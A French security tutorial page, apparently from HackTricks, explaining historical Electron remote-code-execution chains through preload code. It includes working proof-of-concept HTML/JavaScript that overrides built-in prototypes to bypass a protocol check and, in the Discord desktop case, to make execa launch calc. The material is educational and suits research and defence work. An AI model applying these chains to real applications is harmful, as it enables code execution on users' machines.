# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>RCE dans Electron via contextIsolation et le code preload

{{#include ../../banners/hacktricks-training.md}}

Il s’agit de **chaînes d’exploitation historiques** dans lesquelles le code preload partageait des primitives JavaScript ou des API privilégiées avec du contenu de renderer contrôlé par un attaquant. Lorsque l’isolation du contexte est activée, preload et la page ont normalement des environnements JavaScript distincts ; les modifications de prototypes effectuées dans la page n’affectent donc pas automatiquement les objets preload. Vérifiez la chaîne d’exploitation avec la version exacte d’Electron/de l’application et l’implémentation du bridge.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Exemple 1

Exemple tiré de [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Ce code ouvre les liens http(s) avec le navigateur par défaut :

![RCE dans Electron via contextIsolation et le code preload - Exemple 1 : ce code ouvre les liens http(s) avec le navigateur par défaut](<../../images/image (768).png>)

Dans l’application historique concernée, une navigation vers un fichier local telle que `file:///C:/Windows/System32/calc.exe` pouvait atteindre un chemin de lancement du système d’exploitation ; `SAFE_PROTOCOLS.indexOf` était censé l’empêcher.

Un attaquant pouvait donc injecter ce code JS via une XSS ou une navigation arbitraire de page :

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Comme l’appel à `SAFE_PROTOCOLS.indexOf` renverra toujours 1337, l’attaquant peut contourner la protection et exécuter calc. Exploit final :

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Consultez les diapositives d’origine pour découvrir d’autres moyens d’exécuter des programmes sans qu’une demande d’autorisation s’affiche.<sup>[[1]](#references)</sup>

La chaîne d’exploitation historique de Discord envisageait également le chargement d’une URL `file://127.0.0.1/electron/rce.jar` de type UNC comme autre voie d’exécution potentielle ; vérifiez qu’elle est accessible avec la version exacte de Windows/Electron.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Exemple 2 : RCE dans l’application Discord

Exemple tiré de [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

En examinant les scripts preload, j’ai découvert que Discord expose à la page la fonction qui permet à certains modules autorisés d’être appelés via `DiscordNative.nativeModules.requireModule('MODULE-NAME')`.\
Ici, je ne pouvais pas utiliser directement des modules permettant d’obtenir une RCE, comme le module _child_process_ , mais j’ai **trouvé un moyen d’obtenir une RCE en redéfinissant les méthodes intégrées de JavaScript** et en perturbant l’exécution du module exposé.

Voici la PoC. J’ai pu confirmer que l’application **calc** **s’ouvrait** lorsque j’a**ppelais la fonction `getGPUDriverVersions`** , définie dans le module nommé « _discord_utils_ », depuis les devTools, tout en **redéfinissant `RegExp.prototype.test` et `Array.prototype.join`**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

La fonction `getGPUDriverVersions` tente d’exécuter le programme avec la bibliothèque « _execa_ », comme suit :

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

En général, _execa_ tente d’exécuter « _nvidia-smi.exe_ », indiqué dans la variable `nvidiaSmiPath`. Cependant, en raison de la redéfinition de `RegExp.prototype.test` et de `Array.prototype.join`, **l’argument est remplacé par «**_**calc**_**» chez _execa**_ **lors de son traitement interne.**

Plus précisément, l’argument est remplacé en influençant les chemins de résolution de commande et de traitement des arguments dans l’analyseur historique `cross-spawn`.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Electron : exploiter l’absence d’isolation du contexte - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [RCE dans l’application de bureau Discord](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — Isolation du contexte](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [Révision de l’analyseur `node-cross-spawn` et chemins exacts utilisés par la chaîne (lignes 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
